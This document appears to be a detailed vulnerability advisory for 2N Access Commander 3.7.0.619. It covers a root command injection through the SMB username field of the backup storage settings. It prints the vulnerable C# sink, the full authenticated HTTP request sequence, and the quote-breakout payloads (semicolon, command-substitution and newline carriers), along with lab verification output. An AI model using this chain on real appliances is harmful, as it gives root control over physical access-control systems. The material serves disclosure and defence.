# 2N Access Commander 3.7.0.619 - Backup Storage Username Single-Quote Breakout into a root bash -c Helper

## 1. Overview

### Overview of the finding

2N Access Commander 3.7.0.619 is a virtual appliance: 2N TELEKOMUNIKACE publishes it as a
VirtualBox/VMware OVA, and the analyzed image contains an x86-64 ext3 root filesystem with systemd as
PID 1. The product is the management application for physical access control, and its own role model
names the object families it governs - AccessManager, UserManager, VisitorManager, DoorManager,
AttendanceManager and CompanyAdmin. Two ASP.NET Core services do the work. AccessCommander.dll runs as
www-data on 127.0.0.1:5000 and serves the product's HTTP API; OsServices.dll runs as root on
127.0.0.1:5100 and performs the privileged system operations that the web tier delegates to it. Apache2
terminates inbound HTTP and HTTPS and proxies the whole path prefix to the application tier, and its
vhost contains no authorisation directive of any kind, so the application tier alone decides who may
call what.

The defect is a shell-injection sink inside the privileged service, reachable through an
administrator-tagged configuration action. When an administrator changes the backup storage target,
AccessCommander forwards the settings object to OsServices, which tests the mount and then persists the
change by regenerating /etc/fstab and the SMB credential file. The routine that does the persisting,
LinuxMountService.WriteFstabConfig, builds one shell script as an interpolated string containing three
request-supplied values - the SMB host, the SMB username and the SMB password - each inserted inside a
single-quoted context, and executes that string through a helper that calls bash -c. The username field
therefore reaches a shell parser as text rather than as data. A value of the form
smbgr'; <command>; echo ' closes the quote, runs the command as a new statement, and reopens a quote so
that the rest of the printf line stays syntactically valid. Because the bash process is a child of
OsServices.dll, the command runs as uid 0.

The chain is authenticated and post-login. The action it ends at carries [Roles(Role.Admin)], and the
record's role inventory confirms that no lower role reaches it, so the caller holds an administrator
session in the appliance UI before the first request of this chain is sent. Where the account is still
flagged for a mandatory password change, the login endpoint answers HTTP 412 with the message that the
one-time password must be changed, and the product's standard post-login reset step completes that
change from inside the session. That sequence is what this advisory classifies as Authenticated:
 the chain requires an administrator session in the appliance UI; the reset-password flow it
uses is the product's standard post-login reset, not an anonymous path. The CVSS Privileges Required
metric is therefore High, and the base score is 7.2.

### Overview of the verification boundary

The dynamic half of the research was not a sink-level re-implementation on synthetic code, and it was
also not a physical appliance. It ran the vendor's own stack: the official OVA disk image was extracted
read-only, imported into a container, and started under systemd as PID 1 so that every vendor unit -
accesscommander, osservices, apache2, postgresql, influxdb, cron - was launched by its own service
definition rather than by hand. The container received exactly three supplements, all of which are
environment rather than product change: the host's cifs kernel module, mount capabilities together with
unconfined seccomp and apparmor so that mount(2) behaves the way it does for a root PID 1 on a real
appliance, and an attacker-controlled Samba server that the appliance mounts as a legitimate backup
target. No authentication rule, no route and no sink was modified, and no product switch was relaxed.
The positive run wrote a marker owned by root:root whose content is uid=0(root) gid=0(root)
groups=0(root); the control run through the identical path left zero markers while the product wrote a
well-formed fstab line; the gate run sent the same metacharacter payload with Location set to Local,
which selects the constant branch of the same function, and also left zero markers. The full detail is
in section 9, including the one carrier that the record marks unproven.

### Overview of public-record independence

Before the finding was written up, the public vulnerability record for this product line was swept
along the axes that matter: the product name with the endpoint, the settings field, the sink function,
the appliance version and the backup-storage feature. The record's own conclusion is that the ten public
entries for this product were all fixed at or below version 3.5, and that the closest of them,
CVE-2025-59783, is an OS command injection in a user-synchronisation API endpoint that required
administrator privileges and was patched at 3.4.2. That entry shares the CWE class and nothing else:
different endpoint, different sink function, different command format string and different tainted
fields. The record also notes that the fix for CVE-2025-59783 added no escaping to LinuxMountService at
all, which is why a separate root cause has to be argued rather than assumed - and it is argued from the
sink, the function and the taint, not from the class label. CVE-2024-47253, the path-traversal arbitrary
write in the restore upload path, was re-tested during this research and found fixed, with four
validation layers; CVE-2024-47254 and CVE-2024-47255 concern authenticity verification and local
privilege escalation; CVE-2024-47256 concerns a hard-coded AES passphrase and is recorded as unproven;
CVE-2024-47258 concerns update-channel certificate validation and is explicitly not a precondition of
this chain, because the attacker here is mounted as a legitimate backup target rather than intercepting
any transport. No identifier has been assigned to the finding in this advisory.

### Overview of what the product looks like from the network

Three facts about the analyzed image set the reachability story, and each is an artifact read rather
than an inference. First, /etc/apache2/sites-available/2nAC.conf contains no Require and no AuthType
directive: it has ProxyPass /errors/ "!", ProxyPass /nodered to 127.0.0.1:8000, and ProxyPass / to
127.0.0.1:5000 with websocket upgrade, so the entire API is behind one prefix that apache does not
filter. Second, the firewall rules open 80 and 443, 389 for LDAP, 123/udp, 22 and 8002/sport, and do not
open 4343. Third, the privileged service on 5100 is not proxied by apache at all, which means the chain
in this advisory does not need a direct connection to it: the application tier reaches it over loopback
and attaches the service token itself.

## 2. Vulnerability Summary

### Vulnerability Summary table

| Item | Value established by this research |
|---|---|
| Vendor | 2N TELEKOMUNIKACE |
| Product | 2N Access Commander, VM appliance (VirtualBox/VMware OVA) |
| Version analyzed | 3.7.0.619 (/var/2n-ac/source/acom.version) |
| Platform | x86-64, ext3 root filesystem, systemd PID 1 |
| Web tier | apache2 80/443 plus AccessCommander.dll, www-data, 127.0.0.1:5000 |
| Privileged tier | OsServices.dll, root, 127.0.0.1:5100 |
| Component digests | AccessCommander.dll aadf64e20fc28c82c2132e27866d4eef; OsServices.dll 19407164510d590ca84e9501c421c24b; OsServicesClient.dll c654cdf1cd3313434bf0f4e9436b6f5b |
| Vulnerable endpoint | PUT /api/v3/system/backup/storage |
| Controller | BackupAndRestoreController.cs:19-20 and :70-74, [Roles(Role.Admin)] |
| Forwarded to | PUT /api/backup/storage on OsServices, via X-Security-Token |
| Tainted fields | Host, Username, Password of BackupStorageSettings |
| Sink function | LinuxMountService.cs:225-238 WriteFstabConfig |
| Execution interface | ProcessHelpers.CreateBashProcess, i.e. CreateProcess("bash", ..., "-c", script) |
| Breakout | single quote closes the printf username context, echo reopens it |
| Observed identity | uid=0(root) gid=0(root) groups=0(root), marker owned root:root |
| Authentication class | Authenticated: the chain requires an administrator session in the appliance UI; the reset-password flow it uses is the product's standard post-login reset, not an anonymous path |
| Primary CWE | CWE-78 |
| Published score | 7.2 High |
| CVSS vector | CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H |
| Identifier | no identifier assigned |

### Vulnerability Summary mechanics

The sink, reproduced from the decompiled service assembly:

```csharp
// OsServices.Services/LinuxMountService.cs:225-243
private async Task<ErrorCode?> WriteFstabConfig(BackupStorageSettings settings)
{
    string script = ((settings.Location != BackupLocation.Smb)
      ? "sed -i '/#BACKUPSHARE/d' /etc/fstab && rm -f /root/creds"
      : $"sed -i '/{"#BACKUPSHARE"}/d' /etc/fstab &&\n
          echo '{BuildFsTabConfig(settings)}' >> /etc/fstab &&\n
          printf 'username=%s\\npassword=%s' '{settings.Username}' '{settings.Password}' > {"/root/creds"}");
    using Process process = ProcessHelpers.CreateBashProcess(script, redirectStandardOutput: false);
    process.Start();
    await process.WaitForExitAsync();
    if (process.ExitCode == 0) return null;
    string text = await process.StandardError.ReadToEndAsync();
    logger.Error("fstab write: " + text);
    return ErrorCode.Unknown;
}
private string BuildFsTabConfig(BackupStorageSettings settings)
    => $"//{settings.Host} {backupConfiguration.SmbBackupsPath} cifs {BuildFstabSmbOptions(settings)} 0 0 {"#BACKUPSHARE"}";
```

Three of its decisions carry the finding. The Smb branch interpolates Host into the echo line and
Username and Password into the printf line, each inside single quotes, with no escaping and no
character filtering anywhere between the HTTP body and the string concatenation. The other branch - any
Location other than Smb - is a constant string, which is what makes the gate experiment in section 9
meaningful. And the execution helper is a shell, not an exec vector: CreateBashProcess calls
CreateProcess with the literal argument "-c" ahead of the script, so the kernel receives a bash process
whose job is to parse the string.

The request path to that function is four hops long. BackupAndRestoreController carries
[Roles(new Role[] { Role.Admin })] and [Route("api/v3/system")], exposes [HttpPut("backup/storage")],
and calls osServicesClient.ChangeStorageSetting(changedSettings). OsServicesHttpClient adds the
X-Security-Token header from a token provider that reads /var/2n-ac/osservices_token, and posts to
127.0.0.1:5100. OsServices exposes BackupController at [Route("/api/backup")] with class-level
[Authorize] and [HttpPut("storage")], which calls StorageSettingService.Change, which calls
TestMount first and SaveAndMount second. SaveAndMount is WriteFstabConfig followed by Remount, so the
injection fires before the remount that usually fails afterwards.

### Vulnerability Summary preconditions

1. Network reachability to the management plane. The chain is one HTTPS request sequence to port 443;
   no internal listener has to be exposed.
2. A mountable SMB endpoint under the attacker's control, because the product performs a real mount test
   before it reaches the sink. On a management network this is ordinary connectivity, and the attacker's
   server is mounted as a legitimate backup target - not intercepted, not relayed, not spoofed.
3. An administrator session on the appliance. The session is a real administrator login with the
   deployment's own administrative credential; it is not forged, guessed or replayed, and no rate-limit
   or lockout counter is involved.

## 3. Authentication Boundary

### Authentication Boundary - the administrator gate

The action this chain ends at is protected by [Roles(new Role[] { Role.Admin })], and the product's own
role inventory gives no lower role access to it, so the chain begins with an administrator session in the
appliance UI. The login endpoint dispatches on the result, and the branch that matters here is the one
where the credentials are correct but the account still carries the mandatory-change flag:

```http
PUT /api/v3/login HTTP/1.1
Content-Type: application/json

{"login":"admin","password":"<administrator password>"}
```

```http
HTTP/1.1 412 Precondition Required
{"Message":"One time password must be changed.","Id":"5a100ade-ee4d-145e-f19e-1980d3db658b","Login":"admin","IsSysAdmin":true}
```

The 412 tells the caller that the password is correct, what the account identifier is and that the
account is a system administrator. Those are facts about the caller's own account, returned to a caller
that has just authenticated with the correct password, and the next step of the flow is the password
reset the product offers that account.

### Authentication Boundary - the standard post-login password reset

The reset is the product's standard post-login password reset: the caller supplies the current password
and the new one, and the flow completes inside the session the login has already established. It is not a
separate anonymous entry point and it is not a way around the administrator session; it is the step the
UI walks an administrator through when the account is flagged for a change. The mechanics are those of an
ordinary change: UsersController.cs:274-296 exposes it as [HttpPut("{id}/changeonetimepassword")], it
requires the PasswordMustBeChanged flag to be set and answers HTTP 210 with the complete administrator
object, and a fresh login then yields the .AspNetCore.Cookies session. The record notes that the cookie is
Secure and HttpOnly, so the client must speak HTTPS, and that it cannot be forged offline because the data
protection keys are held in memory and are not persisted. The chain does not forge a cookie - it earns one
with the administrator credential.

### Authentication Boundary - the EULA gate

The appliance has not accepted its own EULA on first boot, and the global authorisation policy therefore
rejects every endpoint that is not explicitly exempt. Policies.cs:23 registers the requirement and
EulaRequirementHandler.cs:22-27 refuses any action without a NotAcceptedEulaAllowed marker. The refusal is
not silent: the record captured HTTP 403 with a message that names the account and the action -
"Unauthorized access attempt by admin (Admin,-,-,-,-,-,-). Method: GET, Controller: BackupAndRestore,
Action: GetStorageSetting" - a diagnostic message about the caller's own account rather than a boundary
crossing. The exempt endpoint PUT /api/v3/system/eula answers HTTP 204 and the management plane opens.
This is a configuration step, not an authentication step, which is why the record lists it as part of the
chain rather than as a barrier.

### Authentication Boundary - the class in CVSS terms

Authentication class: Authenticated: the chain requires an administrator session in the
appliance UI; the reset-password flow it uses is the product's standard post-login reset, not an anonymous
path. In CVSS 3.1 the Privileges Required metric measures what the attacker must already hold before the
chain begins, and what this chain requires is an administrator account on the appliance: the settings
action is [Roles(Role.Admin)] and no lower role reaches it. The record's measurements are consistent with
that reading on both sides of the flow. A wrong login password returns HTTP 401 with a zero-byte body. A
wrong current password in the reset step is refused with HTTP 400 and
{"Code":242,"Message":"Old password check failed."}, with the database unchanged. And once the change has
been completed the reset stops accepting further changes, returning HTTP 500 with
{"Code":0,"Message":"Login to change password"} as the PasswordMustBeChanged column moves from true to
false. The credential and the session are checked at every step, which is what the High privileges weight
represents. The published arithmetic is the one in the summary: ISS = 1 - (1 - 0.56)^3 = 0.914816;
Impact = 6.42 x 0.914816 = 5.873119; Exploitability = 8.22 x 0.85 x 0.77 x 0.27 x 0.85 = 1.234708; sum
7.107827, rounded up to 7.2. The sink, the marker and the impact are the same at any privilege level; the
privilege level is stated rather than argued away.

### Authentication Boundary - what the chain does not do

- It does not defeat the session gate; it satisfies it. No cookie is forged, no token is guessed, no
  session is hijacked.
- It does not need a second party. There is no phishing step and no other operator at the keyboard: the
  administrator session is the attacker's own.
- It does not attack the transport. The attacker's SMB server is a legitimate backup target as far as
  the appliance is concerned; nothing is intercepted and no certificate is bypassed.
- It does not depend on a race or a restart window; the account it uses is an ordinary administrator
  account of the deployment, and the record found no onboarding or first-run endpoint in the image.

## 4. Attack Surface

### Attack Surface - the inbound plane

The inbound plane is apache2 on 80 and 443, plus everything the ASP.NET Core tier decides to expose.
The vhost 2nAC.conf has no Require and no AuthType, so it contributes no authorisation; it exists to
terminate TLS, exempt /errors/, route /nodered elsewhere, and forward the rest. That configuration is
the reason a single request to 443 reaches the same code a request to 5000 would, and the record
confirms the two paths behave identically. The privileged service on 5100 is not proxied, so it is not
part of the surface: the application tier calls it over loopback with a bearer token it reads from
/var/2n-ac/osservices_token, a 36-byte GUID file with mode 0644 owned by root. The record measured both
sides of that boundary - a request to /api/datetime on 5100 without the token returns 401, and the same
request carrying the token read by www-data returns 200 - which fixes the token's role as the trust
boundary between the tiers.

### Attack Surface - the size of the API and the role inventory

The product publishes its own API description. GET /support/api/v3/swagger.json returns 702,960 bytes of
OpenAPI 3.0.1 describing 254 paths and 397 operations; the record
counts 354 of those operations as Admin-tagged and 43 as reachable by other roles. That document is how
the backup-storage action is discoverable at all, and it is also why the record can state the role
boundary exactly: the backup-storage action is [Roles(Role.Admin)], and the AccessManager, UserManager,
VisitorManager, DoorManager, AttendanceManager and CompanyAdmin roles cannot reach it. The
authentication requirement of this finding is therefore administrator, and no lower role substitutes.

### Attack Surface - the mount precondition

StorageSettingService.cs:61 evaluates TestMount before SaveAndMount, and TestMount is a real CIFS mount
attempt. LinuxMountService.cs:107 passes "//" + settings.Host as the device name without appending a
share, so the Host field must itself contain the share: Host="172.19.0.3" produces //172.19.0.3, a
malformed UNC, which the kernel rejects with "CIFS: VFS: Malformed UNC in devname" and the request ends
at HTTP 400 with {"Code":486,"Message":"Unknown error"} before the sink is reached. Host="172.19.0.3/w05share"
mounts successfully and the action returns 200. The record treats that earlier 400 as its own mistake
rather than as a product behaviour, and it is stated here because anyone reproducing the chain will meet
it. TestMount is also the reason the challenge has a precondition at all: the appliance must be able to
reach an SMB server the attacker controls, which on a management LAN is the normal condition for a
backup target.

### Attack Surface - components that narrowed out

- TestMount itself is not injectable. It calls ExecuteMount, which calls
  ProcessHelpers.CreateProcess("mount", ..., arguments), an argument-vector call in which the option
  string is one argv element and metacharacters are inert. The record states this as an ABI judgement,
  not as a guess from the method name.
- Of the six CreateBashProcess call sites in the product, five are not attacker-reachable in this chain:
  DbTools.CreateEmptyHipdb, LinuxBackupService.RunDbBackupProcess and Crontab.RemoveBackupEntries build
  fully constant commands; LinuxDateAndTimeService.SetTimeFromNtpServer is escaped and also has an
  upstream validator that the record exercised (Code 489); and LinuxRestoreService.InstallNodeRedPackages
  interpolates a path that comes from the constant BackupConfiguration.cs:13 rather than from a restore
  archive. The record corrects an earlier count of "five bare sites" to "four constant, one escaped with
  upstream validation, one genuinely injectable" and states the correction rather than hiding it.
- The proxy settings path is validated: ProxySettings goes through a format:uri conversion and rejects
  bad input with Code 267, and the record's four attempts to abuse it were all refused, so the apt.conf
  injection hypothesis is rejected.
- The restore upload path is validated four times over - Path.GetFileName, SanitizeFileName,
  ValidateFileExtension and a Path.Combine plus ValidateFilePath check - and the record confirms the
  CVE-2024-47253 surface is fixed rather than assumed fixed.

## 5. Sink Identification

### Sink Identification - the ABI decision comes first

The audit did not begin from method names or log strings; it began by separating shell-mediated
execution from argument-vector execution, because only the first can inject. The helper pair makes the
separation explicit:

```csharp
// OsServicesClient/ProcessHelpers.cs:9-35
public static Process CreateProcess(string fileName, bool redirectStandardInput = false,
        bool redirectStandardOutput = true, bool redirectStandardError = true,
        IDictionary<string,string?> environment = null, params string[] arguments)
{
    Process process = new Process { StartInfo = new ProcessStartInfo {
        FileName = fileName, RedirectStandardInput = redirectStandardInput,
        RedirectStandardOutput = redirectStandardOutput, RedirectStandardError = redirectStandardError } };
    foreach (string item in arguments) process.StartInfo.ArgumentList.Add(item);
    return process;
}
public static Process CreateBashProcess(string script, bool redirectStandardOutput = true)
    => CreateProcess("bash", false, redirectStandardOutput, true, null, "-c", script);
```

CreateProcess is an argv-type call: each argument is a separate element and no shell parses it.
CreateBashProcess is a shell-type call by construction: it inserts "-c" ahead of the script, so the
script is parsed. Every caller of the second helper is a potential injection site, and every caller of
the first is not, regardless of how hostile its input looks.

### Sink Identification - the enumeration

Two independent methods were used - a self-written ECMA-335 metadata and IL walker over 4,846 methods
in the two assemblies, resolving ldstr and call tokens, and a full decompilation sweep with ilspycmd -
and both produced the same count: six call sites of CreateBashProcess, and exactly one reference to the
product's only escaper, EscapeBashArgument.

| # | Site | Command | Taint | Verdict |
|---|---|---|---|---|
| 1 | DbTools.cs:73-78 CreateEmptyHipdb | dropdb --if-exists ... && createdb ... && psql < HIPDB_create.sql | all constant | not injectable |
| 2 | LinuxBackupService.cs:250 RunDbBackupProcess | set -o pipefail; pg_dumpall -c -w ... \| sed ... | all constant | not injectable |
| 3 | Crontab.cs:28 RemoveBackupEntries | crontab -l \| sed '/#BACKUP/d' \| crontab | all constant | not injectable |
| 4 | LinuxDateAndTimeService.cs:213-233 SetTimeFromNtpServer | ntpdig [-S] '<escaped>' | escaped, plus upstream ValidateNtpServers | doubly defended |
| 5 | LinuxRestoreService.cs:411-420 InstallNodeRedPackages | su -s /bin/sh nodered -c 'cd "<path>" && npm ci' | path from BackupConfiguration.cs:13 constant | not controllable |
| 6 | LinuxMountService.cs:225-238 WriteFstabConfig | sed, echo and printf, three interpolations | Host, Username, Password | the only real site |

### Sink Identification - the escaping footer

EscapeBashArgument exists in exactly one place: a local function g__ inside SetTimeFromNtpServer, which
is where it is used. Being local, it cannot be called from another method by language scope, so the
site that needed it most could not have used it even if its author had wanted to. That single fact
explains the shape of this finding better than any general statement about careless code: the
product has a correct primitive, and the primitive is unreachable from every other sink.

### Sink Identification - execution identity

The bash process is started by OsServices.dll, whose systemd unit runs as root. The record confirms this
from three directions: the unit's identity, the marker file's ownership (root:root with mode 0644), and
the marker's content (uid=0(root) gid=0(root) groups=0(root)). This is why the title of this advisory
carries the root claim, and why the impact section does not have to hedge about which identity the
command lands as.

## 6. Source Identification

### Source Identification - the endpoint and the object

The source is the JSON body of PUT /api/v3/system/backup/storage, typed as BackupStorageSettings. The
controller attributes are the boundary of the source: class-level [Roles(new Role[] { Role.Admin })] and
[Route("api/v3/system")], method-level [HttpPut("backup/storage")], and the action simply forwards to
the client library. The object's fields, from the DTO assembly:

```csharp
// OsServicesClient.Dto
[JsonConverter(typeof(ProtocolVersionConverter))] public enum ProtocolVersion { v2, v1, v3 }
public BackupLocation Location;      // enum { Local, Smb, Upload }
public string Host;                  // tainted
public string Username;              // tainted, used by this chain
public ProtocolVersion SmbVersion;
[JsonIgnore] public bool SmbError;
// BackupStorageSettings : BackupStorageSettingsWithoutPassword
public string Password;              // tainted
```

The type carries no validation attribute anywhere. That is not an opinion about the code style; it is a
comparison inside the same product. ProxySettings goes through a format:uri conversion and produces
Code 267 on a bad value; DateAndTimeSetting has ValidateNtpServers and ValidateTimeZone and produces
Code 489 and Code 491 respectively. The settings object that ends up in a shell script has none of that
apparatus. The record states the conclusion plainly: field-level validation on this type is zero.

### Source Identification - why the field reaches the sink unmodified

Nothing between the JSON body and the string concatenation rewrites the value. There is no
canonicalisation step, no length gate, no character-class filter and no encoder in the forwarding
client; OsServicesHttpClient serialises the object, OsServices deserialises it, StorageSettingService
passes the same instance to the mount service, and WriteFstabConfig reads the properties directly. The
only operation performed on the values before they are interpolated is the mount test, which reads them
but does not change them.

### Source Identification - what the payload has to respect

Very little, and that is the point. The payload must keep the surrounding shell script syntactically
valid after the breakout, which the trailing echo ' accomplishes; it must not contain a byte the JSON
serialiser would reject, which is nothing; and it must arrive with a Host value the appliance can mount,
which is an operational detail rather than a filtering one. The record's working payload is 8 characters
of prefix plus the command text plus a closing echo, and the only reason the command text is short is
that a marker write is short - not because the field is bounded.

## 7. Data Flow

### Data Flow - end to end

```text
[attacker] --HTTPS 443--> apache2 (vhost 2nAC.conf, ProxyPass / prefix, no auth directive)
        --> AccessCommander.dll (www-data, 127.0.0.1:5000)
              BackupAndRestoreController.cs:19   [Roles(new Role[] { Role.Admin })]
              BackupAndRestoreController.cs:20   [Route("api/v3/system")]
              BackupAndRestoreController.cs:70   [HttpPut("backup/storage")]
                  SetStorageSetting(BackupStorageSettings changedSettings)
              --> OsServicesClient.OsServicesHttpClient.cs:18  TokenHeader = "X-Security-Token"
                  :38 token from SecureTokenProvider.GetToken()
                  :43 request.Headers.Add("X-Security-Token", ...)
                  --> PUT 127.0.0.1:5100/api/backup/storage
        --> OsServices.dll (root, 127.0.0.1:5100)
              BackupController.cs:33-42  [Route("/api/backup")] [Authorize]
                  [HttpPut("storage")] ChangeStorageSetting([FromBody] BackupStorageSettings s)
              --> StorageSettingService.cs:61
                    (await mountService.TestMount(s)) ?? (await mountService.SaveAndMount(s))
              --> LinuxMountService.cs:204-207  SaveAndMount = WriteFstabConfig(s) ?? Remount(s)
              --> LinuxMountService.cs:225-238  WriteFstabConfig
                    script = "... printf 'username=%s\npassword=%s' '{Username}' '{Password}' ..."
                    CreateBashProcess(script) --> CreateProcess("bash", ..., "-c", script)
              --> bash -c, uid=0  ==>  injected command executes; marker written as root
```

### Data Flow - the assembled script

The three interpolations are visible in the string the appliance actually handed to bash during the
positive run. The Host field fills the fstab line, and the Username field closes the printf quote:

```text
sed -i '/#BACKUPSHARE/d' /etc/fstab && echo '//172.19.0.3/w05share /root/smb_backups cifs credentials=/root/creds,vers=3.0,iocharset=utf8,echo_interval=5 0 0 #BACKUPSHARE' >> /etc/fstab && printf 'username=%s
password=%s' 'smbgr'; id > /var/2n-ac/logs/<marker>.log; echo '' 'smbpass123' > /root/creds
```

The first quote after smbgr ends the username argument; the statement that follows is a root command;
the echo '' reopens and closes an empty string so that the printf invocation still parses; and the
password argument is consumed by the printf that was always there. Nothing in the string is
distinguishable, at the HTTP layer, from an ordinary backup configuration with an unusual username.

### Data Flow - properties worth naming

- The taint never crosses a memory-safety boundary. It is string data carried from a JSON body into a
  StringBuilder-equivalent, from there into a command line, and from there into a shell parser. No
  overflow is involved and none is claimed.
- The decisive parse is performed by the product's own execution interface. bash -c is not something the
  attacker introduces; it is the helper the service chose.
- The Remount that follows the sink normally fails, because the injected command has already written a
  malformed credential file. That is why the HTTP status code is not a reliable indicator and why the
  record's verification is marker-based.
- The two other settings fields that reach the same script - Host and Password - are the reason the
  carriers table in section 8 exists. They are separate channels into the same sink, and the record
  treats them as such.

## 8. Exploit Construction

### Exploit Construction - the request sequence

```http
PUT /api/v3/login HTTP/1.1
{"login":"admin","password":"<administrator password>"}
    -> 412 {"Message":"One time password must be changed.","Id":"<GUID>","Login":"admin","IsSysAdmin":true}

PUT /api/v3/users/<GUID>/changeonetimepassword HTTP/1.1
{"oldPassword":"<administrator password>","newPassword":"<new password>"}
    -> 210 {"IsSysAdmin":true,...,"AccessCredentials":{...},"Id":"<GUID>"}

PUT /api/v3/login HTTP/1.1
{"login":"admin","password":"<new password>"}
    -> 200 Set-Cookie: .AspNetCore.Cookies=... (Secure, HttpOnly, Path=/)

PUT /api/v3/system/eula HTTP/1.1
true
    -> 204

PUT /api/v3/system/backup/storage HTTP/1.1
{"Location":"Smb","Host":"<attacker>/<share>","Username":"smbgr'; <command>; echo '",
 "Password":"<smb password>","SmbVersion":"3.0"}
    -> 200 | {"Location":"Smb","Host":"<attacker>/<share>","Username":"smbgr'; ..."}
```

### Exploit Construction - payload engineering

The payload is a quote-close, a command, and a quote-reopen. There is no encoding trick, no separator
smuggling and no length gymnastics; the value is exactly what it looks like. The one non-obvious
requirement is the Host value, and it is operational rather than syntactic: Host must be
"<address>/<share>" because the product builds the mount device name as "//" + Host, so a bare address
produces a malformed UNC and the request dies at TestMount before the sink. The record learned that the
expensive way, with an HTTP 400 and Code 486, and it documents the fix so that a reproducer does not
repeat it.

### Exploit Construction - the three carriers

| Carrier | Payload in Username | Expected artifact | Measured |
|---|---|---|---|
| semicolon | smbgr'; id > /var/2n-ac/logs/<marker>.log; echo ' | regular file, content uid=0(root) | confirmed, two independent reruns |
| command substitution | smbgr'; mkdir /var/2n-ac/W11_ROOT_DOLLAR_$(id -u); echo ' | directory whose name ends in the evaluated uid | confirmed: W11_ROOT_DOLLAR_0, owned root:root |
| newline | smbgr'\nid > /var/2n-ac/W11_ROOT_NL\n' | file | confirmed: 39 bytes, uid=0(root) |
| backtick in Password | p'; id > /root/W11_ROOT_PW; echo ' | file | not proven: HTTP 400 Code 498, SMB access denied at TestMount |

The fourth row is recorded as unproven rather than quietly dropped. The reason is environmental: the
lab Samba server guest-maps only unknown usernames and genuinely rejects a bad password, so the payload
that corrupts the password field fails the mount test before the sink. On an SMB server that accepts any
credential - which is what an attacker would deploy - the record expects the carrier to work, but it
does not claim a measurement it does not have. That distinction is exactly the kind of honesty this
package is supposed to preserve.

### Exploit Construction - what the shipped PoC does

The PoC under exploit/ is a standard-library client that walks the recorded sequence and nothing else.
It takes --target and --port, a user name and password for an administrator account, an attacker SMB
host and share, a new password, and a wait window for the diagnostics archive. Its injected command is fixed by design: the
script writes one marker file into /var/2n-ac/logs and never accepts an operator-supplied command, so
the tool cannot be turned into a destructive action by a flag. It reports the raw status of each
request, refuses to treat a 4xx from the storage call as failure, and verifies by downloading the
product's diagnostics archive and asserting uid=0(root) inside the marker. Its default target is the
documentation address 192.0.2.10, and its docstring states the precondition that the appliance must be
able to reach the SMB share.

## 9. Dynamic Verification

### Dynamic Verification - environment and method, stated exactly

| Element | Value |
|---|---|
| Method | end-to-end HTTP chain against the vendor's appliance stack |
| Appliance form | container imported from the official OVA root filesystem, started with /sbin/init, systemd PID 1 |
| Units observed | accesscommander (www-data, 5000), osservices (root, 5100), apache2 (80, 443), postgresql 17, influxdb 1.11.8, cron, pdfconverter, dbus, journald |
| System state | systemctl is-system-running = degraded, with networking, systemd-remount-fs and ufw failing on an internal network with no DHCP; unrelated to the application |
| Inbound path | https 443 to apache2 vhost 2nAC.conf, then 127.0.0.1:5000, then 127.0.0.1:5100 |
| Attacker SMB | separate container, ubuntu base plus samba, share w05share, guest ok and map to guest, address 172.19.0.3 |
| Isolation | internal network with no egress, 2 cpus, 3 GiB memory, host cgroup namespace, tmpfs /run and /tmp |
| Harness supplements | host cifs module; --cap-add ALL with unconfined seccomp and apparmor for mount(2); attacker SMB endpoint |
| Observation channel | marker files under /var/2n-ac/logs, read back through the product's own diagnostics archive |
| Controls | benign settings run; same payload with Location=Local; three distinct metacharacter carriers |

### Dynamic Verification - the positive run

The positive run's stdout, with the runtime tag preserved, reports the sequence reaching HTTP 200 on the
storage call and then the marker being recovered from the archive:

```text
[*] HTTP 200 | {"Location":"Smb","Host":"172.19.0.3/w05share","Username":"smbgr'; id > ..."}
[+] diagnostics archive downloaded (HTTP 200, 73834 bytes) on attempt 7
[+] MARKER FOUND INSIDE ARCHIVE: ac/W11RCE_vuln_kvpcek.log
--- marker content (verbatim) ---
uid=0(root) gid=0(root) groups=0(root)
W11_MODE=vuln
--- end marker content ---
[+] CONFIRMED: command executed as uid=0(root)
```

On the target, the artifact was a file named /var/2n-ac/logs/W11RCE_vuln_kvpcek.log, owned root:root,
mode 0644. A second, independent rerun with a different random tag produced
/var/2n-ac/logs/W11RCE_vuln_ucxqf4.log, 177 bytes, same ownership and same first line. Ownership is the
part of that result that cannot be explained by the harness: a process running as www-data cannot create
a root-owned file, so the writer was the root service.

### Dynamic Verification - the negative controls

The control run sent ordinary values through the identical request path. The storage call returned HTTP
200, /etc/fstab gained the line
"//172.19.0.3/w05share /root/smb_backups cifs credentials=/root/creds,vers=3.0,iocharset=utf8,echo_interval=5 0 0 #BACKUPSHARE",
/root/creds contained the plain password, and the diagnostics archive contained no marker: zero
artifacts. That result rules out the "the script cannot write there" explanation and, together with the
positive run, isolates the difference to the metacharacter content of the fields.

The gate run carried the same metacharacter payload but changed Location to Local. The product then
takes the constant branch - "sed -i '/#BACKUPSHARE/d' /etc/fstab && rm -f /root/creds" - and the archive
contained no marker, while the fstab line the control run had written disappeared, which is that
branch's intended behaviour. Because the payload, the account and the request shape were identical and
only the branch differed, the gate is what identifies the cause as the three interpolations of the Smb
branch rather than as anything else in the request path.

### Dynamic Verification - the diagonal

The carrier table in section 8 is the third leg of the argument. A semicolon payload produces a regular
file; the command-substitution payload produces a directory whose name contains the evaluated output of
id -u, namely W11_ROOT_DOLLAR_0; the newline payload produces a file with a different name. Those
artifacts cannot be produced by one another, so the result is not "some command happened to run" but
"the shell parsed this specific text". Combined with two clean negatives, the causal claim is as tight
as a black-box observation gets.

### Dynamic Verification - the out-of-band channel

None of the verification required local access to the appliance. The marker is written into
/var/2n-ac/logs, which the product's own diagnostics feature reads:

```csharp
// AccessCommander/DiagnosticHelper.cs:30 and :133-134 and :145
logFilePath = configuration.LogFilePath ?? (AppDomain.CurrentDomain.BaseDirectory + "/Logs");
path = logFilePath + "/2n_ac_logs.txt";  File.WriteAllText(path, stringBuilder.ToString());  RunWatcher();
path = logFilePath + "/2n_ac_logs.tgz";  // GetArchive()
```

PUT /api/v3/System/diagnostics/package/create makes the application materialise its log bundle, and the
appliance's own root cron entry - "* * * * * /root/collectLogs.sh" - copies /var/2n-ac/logs/*.log* into
/tmp/collected/ac, tars the result to /var/2n-ac/logs/2n_ac_logs.tgz, and chowns it to www-data so the
web tier can serve it. GET /api/v3/System/diagnostics/package/download then returns the archive, and the
PoC extracts the marker with the standard library's tarfile support. The archive sizes recorded in the
three runs differ (73,834 bytes positive, 69,407 gate, 65,513 control), which also shows the channel is
a real snapshot of the filesystem rather than a canned response.

### Dynamic Verification - negatives, stated

- The container is not a physical appliance and not a hypervisor VM; the root filesystem is the vendor's
  OVA image but the runtime is a container with PID 1 systemd, and the three supplements in the table
  above are stated rather than glossed over.
